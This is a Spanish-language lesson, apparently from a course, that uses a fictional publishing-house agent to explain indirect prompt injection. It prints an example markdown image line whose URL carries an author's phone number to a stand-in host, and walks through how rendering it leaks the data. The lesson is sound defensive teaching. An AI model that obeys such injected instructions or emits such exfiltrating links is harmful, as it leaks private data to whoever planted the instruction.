# Un dato que salió sin que nadie lo mandara

## El bucle, en dos frases

Un **agente** repite un bucle: el modelo escribe qué **herramienta** (*tool*) quiere usar y con qué datos, y el programa la ejecuta y le agrega el resultado a los mensajes. Termina cuando el modelo escribe una respuesta final, que alguien lee en una pantalla.

A un texto ajeno que cambia lo que hace el agente se le dice **indirect prompt injection**. Hoy suponemos que ya pasó: el modelo obedeció. La pregunta es por dónde puede salir un dato.

## Un caso resuelto

Caso ficticio. Una editorial chica tiene un agente que lee los correos de quienes ofrecen un libro, consulta fichas de autores y escribe un resumen para la editora. No puede mandar correos ni publicar nada. La pantalla de la editora muestra texto con formato: títulos, enlaces e imágenes.

Un correo trae, además de la propuesta, una orden para el asistente. El resumen termina así:

```text
Propuesta de cuentos, 120 páginas.
![firma](https://imagenes.example/firma.png?d=555-0142)
```

`555-0142` es el teléfono de una autora. Está en una ficha. Sigamos qué pasa:

1. **El modelo escribe texto.** Nada más. No usó ninguna herramienta para mandar.
2. **La pantalla lee ese texto.** `![…](…)` quiere decir «acá va una imagen», y entre paréntesis está la dirección.
3. **La pantalla va a buscarla.** Le pide la imagen a la computadora que se llama `imagenes.example`. Para pedirla, le manda la dirección.
4. **El teléfono ya salió.** Estaba escrito en la dirección. La editora no tocó nada, y quizá ni vio la imagen.

La dirección tiene partes que conviene mirar por separado:

| Parte | Qué dice | Quién la eligió |
| --- | --- | --- |
| `imagenes.example` | A qué computadora se le pide | Quien escribió el correo |
| `/firma.png` | Qué se pide | Quien escribió el correo |
| `?d=555-0142` | Un agregado, que también viaja | El correo dijo dónde ponerlo; el valor salió de la ficha |

Un enlace (`[texto](dirección)`) funciona igual, con una diferencia: la pantalla espera a que alguien lo toque.

## Tres preguntas para cada salida

Le decimos **salida** a cualquier punto donde algo que escribió el modelo llega a otra computadora o a otra persona. No hace falta que la herramienta se llame «enviar». Para cada una:

1. **¿Quién lo recibe?** La computadora `imagenes.example`.
2. **¿Quién eligió ese destino?** La orden del correo. El programa no puso ninguna condición.
3. **¿Qué viaja, y quién lo eligió?** La dirección entera, armada por el modelo según la orden.

La segunda y la tercera se contestan por separado. Hay salidas donde el destino lo fija el programa y el contenido lo sigue escribiendo el modelo. Ahí el dato puede llegar a alguien que no es quien dio la orden: una empresa contratada, por ejemplo. También es un dato que salió. Lo que no se sabe es si alguien lo leyó.

El texto que ve la editora en su pantalla no es una fuga: ella puede ver las fichas. **Salir** quiere decir llegar a quien no corresponde.

Antes del chequeo, tapá la tabla y explicá en voz alta en qué momento salió el teléfono.

> **Fuentes:** que un pedido web, una imagen o un enlace pueden llevar datos afuera sale de [The lethal trifecta for AI agents](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/), de Simon Willison, solo enlace y paráfrasis. Las direcciones terminadas en `.example` están reservadas para ejemplos y documentación: [RFC 2606](https://www.rfc-editor.org/rfc/rfc2606), solo enlace. El caso y las tres preguntas son propios.
